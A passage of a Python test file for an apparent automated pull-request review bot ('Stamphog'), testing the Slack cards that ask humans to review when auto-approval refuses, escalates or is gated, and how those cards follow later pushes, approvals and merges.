            "final_verdict": "ESCALATE",
            "reviewer": {"reasoning": "A migration needs an owner's eyes.", "issues": ["drops a column"]},
            "gates": [{"name": "size", "passed": True}],
            "review_body": "Escalated by stamphog.",
        }
    )


def _broadcast_repo_config(team_id: int, *, via_project: bool = False) -> StamphogRepoConfig:
    repo_config = _repo_config(team_id)
    if via_project:
        StamphogProjectSettings.objects.for_team(team_id).create(
            team_id=team_id,
            broadcast_enabled=True,
            broadcast_slack_channel_id=BROADCAST_CHANNEL,
            broadcast_slack_channel_name="reviews",
        )
    else:
        repo_config.broadcast_enabled = True
        repo_config.broadcast_slack_channel_id = BROADCAST_CHANNEL
        repo_config.broadcast_slack_channel_name = "reviews"
        repo_config.save()
    Integration.objects.create(team_id=team_id, kind="slack", config={}, sensitive_config={"access_token": "x"})
    return repo_config


def _ask_people(team_id: int, number: int, sandbox: Any, ask: BroadcastRequestAsk | None = None) -> BroadcastRequest:
    ask = ask or BroadcastRequestAsk(
        requested_by_user_id=None,
        requested_via=BroadcastRequestSource.SLACK,
        requester_slack_user_id="U0ASKER",
        note="Touches billing.",
    )
    with patch.object(activities, "get_sandbox_class_for_backend", lambda backend: sandbox):
        queued = request_manual_review(team_id, None, REPO, number, allow_broadcast=ask)
    assert queued.broadcast_request is not None
    return BroadcastRequest.objects.for_team(team_id).get(id=queued.broadcast_request.id)


def _reactions(ts: str) -> set[str]:
    return fakes.FakeSlackIntegration.reactions.get((BROADCAST_CHANNEL, ts), set())


def _cards() -> list[dict]:
    return [
        m
        for m in fakes.FakeSlackIntegration.posted_messages
        if m["channel"] == BROADCAST_CHANNEL and not m["thread_ts"]
    ]


def _thread_replies() -> list[dict]:
    return [m for m in fakes.FakeSlackIntegration.posted_messages if m["thread_ts"]]


def _rendered(blocks: list[dict]) -> str:
    return json.dumps(blocks, ensure_ascii=False)


def _refresh(request: BroadcastRequest, *, decided_head_sha: str = "") -> BroadcastRequest:
    refresh_broadcast_request(
        team_id=request.team_id, broadcast_request_id=str(request.id), decided_head_sha=decided_head_sha
    )
    request.refresh_from_db()
    return request


@pytest.mark.parametrize(
    "files, engine_output, reviewer_exit_code, permalinks_fail, expect_status, expect_reason",
    [
        pytest.param(
            _pr_files(),
            _refused_engine_output(),
            0,
            False,
            BroadcastRequestStatus.OPEN,
            "*Flagged by auto-approval:*\\n• billing change",
            id="refused",
        ),
        pytest.param(
            _pr_files(),
            _escalated_engine_output(),
            0,
            False,
            BroadcastRequestStatus.OPEN,
            "*Flagged by auto-approval:*\\n• drops a column",
            id="escalate",
        ),
        pytest.param(
            [_big_api_file("lib/big.py", 1300)],
            None,
            0,
            False,
            BroadcastRequestStatus.OPEN,
            "*Needs a person:* it is too large for auto-approval.",
            id="gated_size",
        ),
        pytest.param(
            [_api_file("terraform/main.tf")],
            None,
            0,
            False,
            BroadcastRequestStatus.OPEN,
            "*Needs a person:* it changes infrastructure or CI (main.tf).",
            id="gated_deny_list",
        ),
        pytest.param(
            _pr_files(),
            None,
            1,
            False,
            BroadcastRequestStatus.OPEN,
            "*Needs a person:* auto-approval couldn't finish its review.",
            id="failed",
        ),
        pytest.param(
            _pr_files(),
            fakes.approved_engine_output(),
            0,
            False,
            BroadcastRequestStatus.STAMPHOG_APPROVED,
            None,
            id="approved",
        ),
        # A visible WAIT gets another review of the head, so nobody is asked yet.
        pytest.param(_pr_files(), _waiting_engine_output(), 0, False, BroadcastRequestStatus.PENDING, None, id="wait"),
        # The card is out once Slack takes it. A failed link lookup must not post it again on a retry.
        pytest.param(
            _pr_files(),
            _refused_engine_output(),
            0,
            True,
            BroadcastRequestStatus.OPEN,
            "*Flagged by auto-approval:*\\n• billing change",
            id="refused_without_a_link",
        ),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_broadcast_request_posts_one_card_when_stamphog_does_not_approve(
    team,
    stamphog_chain: StamphogChain,
    files: list[dict],
    engine_output: str | None,
    reviewer_exit_code: int,
    permalinks_fail: bool,
    expect_status: BroadcastRequestStatus,
    expect_reason: str | None,
) -> None:
    _broadcast_repo_config(team.id)
    fakes.FakeSlackIntegration.fail_permalinks = permalinks_fail
    stamphog_chain.recorder.register_pr(
        REPO, 170, _silent_review_pr(170, "sha170a", changed_files=len(files), additions=12, deletions=3), files
    )
    sandbox = fakes.make_fake_sandbox_class(engine_output or fakes.approved_engine_output())
    sandbox.reviewer_exit_code = reviewer_exit_code

    with patch("products.stamphog.backend.temporal.activities.summarize_refusal", return_value=FAST_REFUSAL_SUMMARY):
        request = _ask_people(team.id, 170, sandbox)
    # A second refresh of the same state, as a verdict retry or a repeated ask queues, posts nothing new.
    request = _refresh(request)

    assert request.status == expect_status
    cards = _cards()
    assert len(cards) == int(expect_reason is not None)
    links = [delivery.url for delivery in broadcast_request_to_dto(team.id, request.id).deliveries]
    if expect_reason is not None:
        blocks = _rendered(cards[0]["blocks"])
        assert expect_reason in blocks
        # The refusal note speaks to the author, so a card for reviewers never shows it.
        assert FAST_REFUSAL_SUMMARY not in blocks
        assert "Touches billing." in blocks
        assert "<@U0ASKER>" in blocks
        assert "👀 *Review wanted:*" in blocks
        assert "+12 −3" in blocks
        assert [m["ts"] for m in fakes.FakeSlackIntegration.updated_messages] == [cards[0]["ts"]]
        assert links == [None if permalinks_fail else fakes.slack_permalink(BROADCAST_CHANNEL, cards[0]["ts"])]
    else:
        assert fakes.FakeSlackIntegration.updated_messages == []
        assert links == []


ASKER_USER_ID = 9101


def _earlier_request(
    team_id: int,
    pull_request: PullRequest,
    *,
    days_ago: float,
    delivery: BroadcastRequestDelivery.State | None = BroadcastRequestDelivery.State.POSTED,
    **identity: Any,
) -> None:
    request = BroadcastRequest.objects.for_team(team_id).create(
        team_id=team_id,
        pull_request=pull_request,
        head_sha="sha-earlier",
        status=BroadcastRequestStatus.CLOSED,
        requested_via=BroadcastRequestSource.API,
        **identity,
    )
    if delivery is not None:
        posted = delivery == BroadcastRequestDelivery.State.POSTED
        BroadcastRequestDelivery.objects.for_team(team_id).create(
            team_id=team_id,
            broadcast_request=request,
            kind=BroadcastRequestDeliveryKind.SLACK_MESSAGE,
            state=delivery,
            channel_id=BROADCAST_CHANNEL,
            message_ts="1700000000.000100" if posted else "",
            posted_at=timezone.now() - timedelta(days=days_ago) if posted else None,
        )


@pytest.mark.parametrize(
    "ask, expect_count, expect_line",
    [
        # The same account asked through the API, and the same login, in other letter case, asked on GitHub.
        pytest.param(
            BroadcastRequestAsk(
                requested_by_user_id=ASKER_USER_ID,
                requested_via=BroadcastRequestSource.GITHUB,
                requester_github_login="Dev-Example",
            ),
            3,
            "Asked by Dev-Example · 3rd this week",
            id="from_github",
        ),
        # A Slack user with no PostHog account matches only their own Slack requests.
        pytest.param(
            BroadcastRequestAsk(
                requested_by_user_id=None, requested_via=BroadcastRequestSource.SLACK, requester_slack_user_id="U0ASKER"
            ),
            2,
            "Asked by <@U0ASKER> · 2nd this week",
            id="from_slack",
        ),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_card_counts_the_cards_its_requester_caused_this_week(
    team, stamphog_chain: StamphogChain, ask: BroadcastRequestAsk, expect_count: int, expect_line: str
) -> None:
    repo_config = _broadcast_repo_config(team.id)
    earlier = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=180, author_login="devex-dev"
    )
    everyone_of_theirs: dict[str, Any] = {
        "requested_by_user_id": ASKER_USER_ID,
        "requester_slack_user_id": "U0ASKER",
        "requester_github_login": "dev-example",
    }
    _earlier_request(team.id, earlier, days_ago=1, requested_by_user_id=ASKER_USER_ID)
    _earlier_request(team.id, earlier, days_ago=2, requester_github_login="dev-example")
    _earlier_request(team.id, earlier, days_ago=3, requester_slack_user_id="U0ASKER")
    _earlier_request(team.id, earlier, days_ago=8, **everyone_of_theirs)
    _earlier_request(team.id, earlier, days_ago=1, delivery=None, **everyone_of_theirs)
    _earlier_request(team.id, earlier, days_ago=1, delivery=BroadcastRequestDelivery.State.FAILED, **everyone_of_theirs)
    _earlier_request(
        team.id,
        earlier,
        days_ago=1,
        requested_by_user_id=ASKER_USER_ID + 1,
        requester_slack_user_id="U0OTHER",
        requester_github_login="someone-else",
    )
    stamphog_chain.recorder.register_pr(REPO, 181, _silent_review_pr(181, "sha181a"), _pr_files())

    request = _ask_people(team.id, 181, fakes.make_fake_sandbox_class(_refused_engine_output()), ask)

    (card,) = _cards()
    assert expect_line in _rendered(card["blocks"])
    # The count is the one the card went out with, so a card the same person causes later leaves it alone.
    _earlier_request(team.id, earlier, days_ago=0, **everyone_of_theirs)
    _refresh(request)
    assert expect_line in _rendered(fakes.FakeSlackIntegration.updated_messages[-1]["blocks"])
    assert broadcast_request_to_dto(team.id, request.id).requester_card_count == expect_count


@pytest.mark.parametrize("silent", [False, True], ids=["visible_refusal", "withheld_silent_refusal"])
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_verdict_reaches_a_waiting_request_only_once_github_shows_it(
    team, stamphog_chain: StamphogChain, silent: bool
) -> None:
    repo_config = _broadcast_repo_config(team.id)
    stamphog_chain.recorder.register_pr(REPO, 171, _silent_review_pr(171, "sha171a"), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=171, author_login="devex-dev"
    )
    request = BroadcastRequest.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha171a", requested_via=BroadcastRequestSource.API
    )
    output = {"reviewer_raw": _refused_engine_output()} | ({"review_trigger": "reviewhog_clean"} if silent else {})
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha171a", status=ReviewRunStatus.REVIEWING, output=output
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    run.refresh_from_db()
    request.refresh_from_db()
    assert (run.verdict, run.verdict_withheld) == (ReviewVerdict.REFUSED, silent)
    assert request.status == (BroadcastRequestStatus.PENDING if silent else BroadcastRequestStatus.OPEN)
    cards = _cards()
    assert len(cards) == int(not silent)
    if not silent:
        assert "billing change" in _rendered(cards[0]["blocks"])

    # No stamphog verdict follows a withheld one, so a later refresh asks people, and the card hides what the
    # silent run found.
    request = _refresh(request)
    assert request.status == BroadcastRequestStatus.OPEN
    (card,) = _cards()
    assert ("billing change" in _rendered(card["blocks"])) is not silent


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_card_follows_the_pull_request_after_it_is_posted(team, stamphog_chain: StamphogChain) -> None:
    _broadcast_repo_config(team.id)
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 172, _silent_review_pr(172, "sha172a"), _pr_files())
    request = _ask_people(team.id, 172, fakes.make_fake_sandbox_class(_refused_engine_output()))
    (card,) = _cards()
    assert "Flagged by auto-approval" in _rendered(card["blocks"])
    BroadcastRequestParticipant.objects.for_team(team.id).create(
        team_id=team.id, broadcast_request=request, slack_user_id="U0LOOKER", display_name="Lou"
    )

    recorder.pr_reviews[(REPO, 172)] = [
        {
            "user": {"login": "maintainer", "type": "User"},
            "author_association": "MEMBER",
            "state": "APPROVED",
            "commit_id": "sha172a",
        }
    ]
    with patch("products.stamphog.backend.logic.broadcast_requests.ph_scoped_capture") as scoped_capture:
        request = _refresh(request)
    assert (request.status, request.approved_by_login) == (BroadcastRequestStatus.APPROVED, "maintainer")
    (captured,) = scoped_capture.return_value.__enter__.return_value.call_args_list
    assert captured.kwargs["event"] == "stamphog_broadcast_request_status_changed"
    assert (
        captured.kwargs["properties"]["stamphog_broadcast_request_old_status"],
        captured.kwargs["properties"]["stamphog_broadcast_request_new_status"],
    ) == ("open", "approved")
    approved_card = fakes.FakeSlackIntegration.updated_messages[-1]
    assert "✅ *Approved by maintainer:*" in _rendered(approved_card["blocks"])
    # The work is done, so the reasons a person was needed would read as open work.
    assert "Flagged by auto-approval" not in _rendered(approved_card["blocks"])
    assert not any(block["type"] == "actions" for block in approved_card["blocks"])

    # A push leaves a person's approval standing on GitHub. A delivery such as review_requested can refresh
    # before the review path decided the new head, and then the request and the card wait for that decision.
    recorder.register_pr(REPO, 172, _silent_review_pr(172, "sha172b"), _pr_files())
    # The review path decided an older head, so its refresh must not read this head as decided either.
    for decided_head_sha in ("", "sha172a"):
        request = _refresh(request, decided_head_sha=decided_head_sha)
        assert (request.status, request.head_sha) == (BroadcastRequestStatus.APPROVED, "sha172a")
        assert _thread_replies() == []
    request = _refresh(request, decided_head_sha="sha172b")
    assert (request.status, request.head_sha, request.approved_by_login) == (
        BroadcastRequestStatus.APPROVED,
        "sha172b",
        "maintainer",
    )
    assert _thread_replies() == []
    # A dismissal withdraws the approval, which is also what GitHub does on a push when the repository
    # dismisses stale reviews, so the card asks again.
    recorder.pr_reviews[(REPO, 172)][0]["state"] = "DISMISSED"
    request = _refresh(request)
    assert (request.status, request.head_sha, request.approved_by_login) == (BroadcastRequestStatus.OPEN, "sha172b", "")
    assert "👀 *Review wanted:*" in _rendered(fakes.FakeSlackIntegration.updated_messages[-1]["blocks"])

    recorder.register_pr(REPO, 172, _silent_review_pr(172, "sha172b", state="closed", merged=True), _pr_files())
    request = _refresh(request)
    assert request.status == BroadcastRequestStatus.MERGED
    assert "🟣 *Merged:*" in _rendered(fakes.FakeSlackIntegration.updated_messages[-1]["blocks"])
    assert len(_cards()) == 1

    # Slack answers an edit of a deleted card with message_not_found, which no retry can fix.
    fakes.FakeSlackIntegration.posted_messages.clear()
    assert _refresh(request).status == BroadcastRequestStatus.MERGED


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "via_project, change",
    [
        pytest.param(False, {"broadcast_enabled": False, "broadcast_slack_channel_id": ""}, id="turned_off"),
        pytest.param(False, {"broadcast_slack_channel_id": "C0OTHER"}, id="moved_to_another_channel"),
        pytest.param(True, {"broadcast_enabled": False}, id="repository_left_the_project_channel"),
        pytest.param(True, {"project_broadcast_enabled": False}, id="project_turned_off"),
    ],
)
def test_a_card_stops_following_the_pull_request_once_broadcast_leaves_its_channel(
    team, stamphog_chain: StamphogChain, via_project: bool, change: dict[str, Any]
) -> None:
    repo_config = _broadcast_repo_config(team.id, via_project=via_project)
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 173, _silent_review_pr(173, "sha173a"), _pr_files())
    request = _ask_people(team.id, 173, fakes.make_fake_sandbox_class(_refused_engine_output()))
    assert len(_cards()) == 1
    if "project_broadcast_enabled" in change:
        StamphogProjectSettings.objects.for_team(team.id).update(broadcast_enabled=change["project_broadcast_enabled"])
    else:
        StamphogRepoConfig.objects.for_team(team.id).filter(id=repo_config.id).update(**change)
    fakes.FakeSlackIntegration.updated_messages.clear()

    recorder.pr_reviews[(REPO, 173)] = [
        {
            "user": {"login": "maintainer", "type": "User"},
            "author_association": "MEMBER",
            "state": "APPROVED",
            "commit_id": "sha173a",
        }
    ]
    request = _refresh(request)

    assert request.status == BroadcastRequestStatus.APPROVED
    assert fakes.FakeSlackIntegration.updated_messages == []
    assert len(_cards()) == 1


@pytest.mark.parametrize(
    "review_mode, expect_status, expect_cards",
    [
        pytest.param(ReviewMode.LABEL, BroadcastRequestStatus.OPEN, 1, id="push_nothing_reviews"),
        # The review of the new head is queued but has not started. A refresh that ran before the run existed
        # would read the head as unreviewed and post the card.
        pytest.param(ReviewMode.ALL, BroadcastRequestStatus.PENDING, 0, id="push_stamphog_reviews"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_push_refreshes_a_broadcast_request_once_stamphog_decided_the_new_head(
    team,
    stamphog_chain: StamphogChain,
    review_mode: ReviewMode,
    expect_status: BroadcastRequestStatus,
    expect_cards: int,
) -> None:
    repo_config = _broadcast_repo_config(team.id)
    repo_config.review_mode = review_mode
    repo_config.save()
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=176, author_login="devex-dev"
    )
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha176a", status=ReviewRunStatus.REVIEWING
    )
    request = BroadcastRequest.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha176a", requested_via=BroadcastRequestSource.API
    )
    stamphog_chain.recorder.register_pr(REPO, 176, _silent_review_pr(176, "sha176b"), _pr_files())
    stamphog_chain.recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"

    with patch("products.stamphog.backend.tasks.tasks._start_review_workflow"):
        stamphog_chain.post_webhook(_synchronize_event(176, "devex-dev", "sha176b"), delivery_id=str(uuid.uuid4()))

    request.refresh_from_db()
    assert (request.status, request.head_sha) == (expect_status, "sha176b")
    assert len(_cards()) == expect_cards


@pytest.mark.parametrize(
    "approval_dismissed, github_review_state, expect_status, expect_cards",
    [
        # Retention kept the approval over a push that left the diff unchanged, so the new head has no run.
        pytest.param(False, "APPROVED", BroadcastRequestStatus.STAMPHOG_APPROVED, 0, id="approval_retained"),
        pytest.param(True, "DISMISSED", BroadcastRequestStatus.OPEN, 1, id="retained_approval_dismissed"),
        # A maintainer dismissed the approval on GitHub, which the product DB does not see.
        pytest.param(False, "DISMISSED", BroadcastRequestStatus.OPEN, 1, id="approval_dismissed_on_github"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_head_that_kept_stamphogs_approval_asks_nobody(
    team,
    stamphog_chain: StamphogChain,
    approval_dismissed: bool,
    github_review_state: str,
    expect_status: BroadcastRequestStatus,
    expect_cards: int,
) -> None:
    repo_config = _broadcast_repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=177, author_login="devex-dev"
    )
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha177a",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.APPROVED,
        verdict_posted_at=VERDICT_POSTED_AT,
        posted_review_id=9,
        approval_dismissed_at=VERDICT_POSTED_AT if approval_dismissed else None,
        output={"retained_head_shas": ["sha177b"]},
    )
    request = BroadcastRequest.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha177a", requested_via=BroadcastRequestSource.API
    )
    stamphog_chain.recorder.register_pr(REPO, 177, _silent_review_pr(177, "sha177b"), _pr_files())
    stamphog_chain.recorder.pr_reviews[(REPO, 177)] = [
        {"user": {"login": "stamphog[bot]", "type": "Bot"}, "state": github_review_state, "commit_id": "sha177a"}
    ]

    with override_settings(STAMPHOG_GITHUB_APP_SLUG="stamphog"):
        request = _refresh(request, decided_head_sha="sha177b")

    assert (request.status, request.head_sha) == (expect_status, "sha177b")
    assert len(_cards()) == expect_cards


@pytest.mark.parametrize(
    "revisits_used, expect_status",
    [
        pytest.param(0, BroadcastRequestStatus.OPEN, id="reviewed_again"),
        pytest.param(_BROADCAST_REVISITS_PER_HEAD, BroadcastRequestStatus.PENDING, id="revisits_used_up"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_asking_people_reviews_again_a_head_that_waits(
    team, stamphog_chain: StamphogChain, revisits_used: int, expect_status: BroadcastRequestStatus
) -> None:
    repo_config = _broadcast_repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=178, author_login="devex-dev"
    )
    for _ in range(max(revisits_used, 1)):
        covering = ReviewRun.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            head_sha="sha178a",
            status=ReviewRunStatus.COMPLETED,
            verdict=ReviewVerdict.WAIT,
            verdict_posted_at=VERDICT_POSTED_AT,
            output={BROADCAST_REVISIT_OUTPUT_KEY: "earlier"} if revisits_used else {},
        )
    stamphog_chain.recorder.register_pr(REPO, 178, _silent_review_pr(178, "sha178a"), _pr_files())

    request = _ask_people(team.id, 178, fakes.make_fake_sandbox_class(_refused_engine_output()))

    assert request.status == expect_status
    assert len(_cards()) == int(expect_status == BroadcastRequestStatus.OPEN)
    newest = ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).order_by("-created_at").first()
    assert (newest == covering) is bool(revisits_used)


@pytest.mark.parametrize("slack_connected", [True, False], ids=["card_on_its_way", "no_slack_integration"])
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_asking_again_shows_no_weekly_count_of_the_first_requester(
    team, stamphog_chain: StamphogChain, slack_connected: bool
) -> None:
    repo_config = _broadcast_repo_config(team.id)
    if not slack_connected:
        Integration.objects.filter(team_id=team.id, kind="slack").delete()
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=179, author_login="devex-dev"
    )
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha179a",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.REFUSED,
        verdict_posted_at=VERDICT_POSTED_AT,
    )
    for days_ago in (1, 2, 3):
        _earlier_request(team.id, pull_request, days_ago=days_ago, requested_by_user_id=ASKER_USER_ID)
    BroadcastRequest.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        status=BroadcastRequestStatus.OPEN,
        head_sha="sha179a",
        requested_by_user_id=ASKER_USER_ID,
        requested_via=BroadcastRequestSource.API,
    )
    stamphog_chain.recorder.register_pr(REPO, 179, _silent_review_pr(179, "sha179a"), _pr_files())

    with (
        patch("products.stamphog.backend.tasks.tasks._start_review_workflow"),
        patch.object(refresh_broadcast_request, "delay"),
    ):
        result = request_review(
            team.id,
            user_id=ASKER_USER_ID + 1,
            repository=REPO,
            pr_number=179,
            allow_broadcast=True,
            requested_via=BroadcastRequestSource.GITHUB,
            requester_github_login="second-asker",
        )

    assert result.broadcast_request is not None
    assert result.broadcast_request.status == BroadcastRequestStatus.OPEN
    assert (result.broadcast_request_created, result.broadcast_request_card_count) == (False, None)
    assert result.broadcast_request_card_blocked is not slack_connected


def _click(
    card: dict, action_id: str, *, workspace: str = "T0CARD", user_workspace: str = "T0CARD", ts: str = ""
) -> None:
    (actions,) = [block for block in card["blocks"] if block["type"] == "actions"]
    action = {"action_id": action_id, "value": actions["elements"][0]["value"]}
    payload = {
        "type": "block_actions",
        "team": {"id": workspace},
        "user": {"id": "U0LOOKER", "name": "lou", "team_id": user_workspace},
        "channel": {"id": card["channel"]},
        "message": {"ts": ts or card["ts"]},
        "actions": [action],
    }
    handler = block_action_handler_for(action_id)
    assert handler is not None
    handler(payload, action)


@pytest.mark.parametrize(
    "click, looking",
    [
        pytest.param({}, True, id="workspace_member"),
        # A person from another workspace in a Slack Connect channel sees the card, but the request is not theirs.
        pytest.param({"user_workspace": "T0GUEST"}, False, id="slack_connect_guest"),
        pytest.param({"workspace": "T0OTHER", "user_workspace": "T0OTHER"}, False, id="other_workspace"),
        pytest.param({"ts": "9999.0001"}, False, id="copied_to_another_message"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_click_on_the_card_marks_who_is_looking(
    team, stamphog_chain: StamphogChain, click: dict, looking: bool
) -> None:
    _broadcast_repo_config(team.id)
    Integration.objects.filter(team_id=team.id, kind="slack").update(integration_id="T0CARD")
    stamphog_chain.recorder.register_pr(REPO, 175, _silent_review_pr(175, "sha175a"), _pr_files())
    request = _ask_people(team.id, 175, fakes.make_fake_sandbox_class(_refused_engine_output()))
    (card,) = _cards()
    updates_before = len(fakes.FakeSlackIntegration.updated_messages)

    _click(card, "stamphog_broadcast.look", **click)

    participants = BroadcastRequestParticipant.objects.for_team(team.id).filter(broadcast_request=request)
    assert [(p.slack_user_id, p.looking) for p in participants] == ([("U0LOOKER", True)] if looking else [])
    updates = fakes.FakeSlackIntegration.updated_messages[updates_before:]
    assert len(updates) == int(looking)
    assert _reactions(card["ts"]) == ({"eyes"} if looking else set())
    if looking:
        assert "<@U0LOOKER> is looking" in _rendered(updates[0]["blocks"])
        _click(card, "stamphog_broadcast.stop_looking", **click)
        assert [p.looking for p in participants.all()] == [False]
        assert "is looking" not in _rendered(fakes.FakeSlackIntegration.updated_messages[-1]["blocks"])
        assert _reactions(card["ts"]) == set()


@pytest.mark.parametrize(
    "github_linked, slack_link, directory_workspace, asked_by_author, expect, expect_absent",
    [
        pytest.param(True, "U0LINKED", None, False, "by <@U0LINKED>", "by devex-dev", id="linked_slack_account"),
        pytest.param(True, None, "T0CARD", False, "by <@U0BYMAIL>", "by devex-dev", id="found_by_email"),
        # Slack's email lookup also returns Slack Connect guests, whose email another workspace controls.
        pytest.param(True, None, "T0GUEST", False, "by devex-dev", "U0BYMAIL", id="slack_connect_guest"),
        pytest.param(False, "U0LINKED", None, False, "by devex-dev", "U0LINKED", id="github_not_connected"),
        pytest.param(True, None, "T0CARD", True, "Asked by <@U0BYMAIL>", "· by <@U0BYMAIL>", id="author_asked"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_the_card_mentions_the_author_in_slack(
    team,
    user,
    stamphog_chain: StamphogChain,
    github_linked: bool,
    slack_link: str | None,
    directory_workspace: str | None,
    asked_by_author: bool,
    expect: str,
    expect_absent: str,
) -> None:
    _broadcast_repo_config(team.id)
    Integration.objects.filter(team_id=team.id, kind="slack").update(integration_id="T0CARD")
    if github_linked:
        UserIntegration.objects.create(
            user=user, kind="github", integration_id="9001", config={"github_user": {"login": "DevEx-Dev"}}
        )
    if slack_link:
        UserIntegration.objects.create(
            user=user, kind="slack", integration_id=slack_link, config={"slack_team_id": "T0CARD"}
        )
    if directory_workspace:
        fakes.FakeSlackIntegration.members_by_email[user.email] = {"id": "U0BYMAIL", "team_id": directory_workspace}
    ask = (
        BroadcastRequestAsk(requested_by_user_id=user.id, requested_via=BroadcastRequestSource.API)
        if asked_by_author
        else None
    )
    stamphog_chain.recorder.register_pr(REPO, 176, _silent_review_pr(176, "sha176a"), _pr_files())

    _ask_people(team.id, 176, fakes.make_fake_sandbox_class(_refused_engine_output()), ask)

    (card,) = _cards()
    assert expect in _rendered(card["blocks"])
    assert expect_absent not in _rendered(card["blocks"])


LINK_WORKSPACE = "T0CARD"
LINK_TS = "1700000100.000100"
POSTER = "U0POSTER"


def _link_channel(team_id: int, *, via_project: bool = False) -> StamphogRepoConfig:
    repo_config = _broadcast_repo_config(team_id, via_project=via_project)
    Integration.objects.filter(team_id=team_id, kind="slack").update(integration_id=LINK_WORKSPACE)
    # Redis outlives the test transaction, and every link test posts as the same person.
    get_client().delete(poster_budget_key(LINK_WORKSPACE, POSTER))
    return repo_config


def _post_link(text: str, *, user_ids: tuple[int, ...], channel: str = BROADCAST_CHANNEL) -> bool:
    return dispatch_channel_message(
        ChannelMessage(
            slack_team_id=LINK_WORKSPACE,
            channel_id=channel,
            message_ts=LINK_TS,
            slack_user_id=POSTER,
            text=text,
            poster_user_ids=lambda: user_ids,
        )
    )


def _link_cards() -> list[dict]:
    return [m for m in fakes.FakeSlackIntegration.posted_messages if m["text"].startswith("Review requested")]


def _link_replies() -> list[str]:
    return [m["text"] for m in fakes.FakeSlackIntegration.posted_messages if m not in _link_cards()]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "via_project", [pytest.param(False, id="repository_channel"), pytest.param(True, id="project_channel")]
)
def test_a_pull_request_link_in_the_broadcast_channel_asks_people_without_a_review(
    team, user, stamphog_chain: StamphogChain, via_project: bool
) -> None:
    repo_config = _link_channel(team.id, via_project=via_project)
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 190, _silent_review_pr(190, "sha190a"), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=190, author_login="devex-dev"
    )
    # A review that has not decided must not hold the card back, because nobody waits for it.
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha190a", status=ReviewRunStatus.REVIEWING
    )
    text = f"Too big for Stamphog, can someone look? <https://github.com/{REPO}/pull/190>"

    assert _post_link(text, user_ids=(user.id,))
    # Slack delivers the post again when the first answer is slow.
    assert _post_link(text, user_ids=(user.id,))

    assert ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).count() == 1
    request = BroadcastRequest.objects.for_team(team.id).get(pull_request=pull_request)
    assert (request.status, request.requested_via, request.requested_by_user_id, request.note) == (
        BroadcastRequestStatus.OPEN,
        BroadcastRequestSource.SLACK_LINK,
        user.id,
        "",
    )
    (card,) = _link_cards()
    assert (card["channel"], card["thread_ts"]) == (BROADCAST_CHANNEL, LINK_TS)
    blocks = _rendered(card["blocks"])
    assert f"Asked by <@{POSTER}>" in blocks
    assert "Auto-approval is reviewing" not in blocks
    assert "@posthog stamp --allow-broadcast" in blocks
    (actions,) = [block for block in card["blocks"] if block["type"] == "actions"]
    assert actions["elements"][0]["url"] == f"https://github.com/{REPO}/pull/190"
    assert _link_replies() == []

    # A push reaches the people looking in the thread of the post, and no review of the new head holds it.
    BroadcastRequestParticipant.objects.for_team(team.id).create(
        team_id=team.id, broadcast_request=request, slack_user_id="U0LOOKER", display_name="Lou"
    )
    recorder.register_pr(REPO, 190, _silent_review_pr(190, "sha190b"), _pr_files())
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha190b", status=ReviewRunStatus.QUEUED
    )
    request = _refresh(request)
    assert (request.status, request.head_sha) == (BroadcastRequestStatus.OPEN, "sha190b")
    (ping,) = _link_replies()
    assert ping == "<@U0LOOKER> new commits were pushed."
    assert fakes.FakeSlackIntegration.posted_messages[-1]["thread_ts"] == LINK_TS
    assert _reactions(card["ts"]) == _reactions(LINK_TS) == {"eyes"}

    ReviewRun.objects.for_team(team.id).filter(head_sha="sha190b").update(
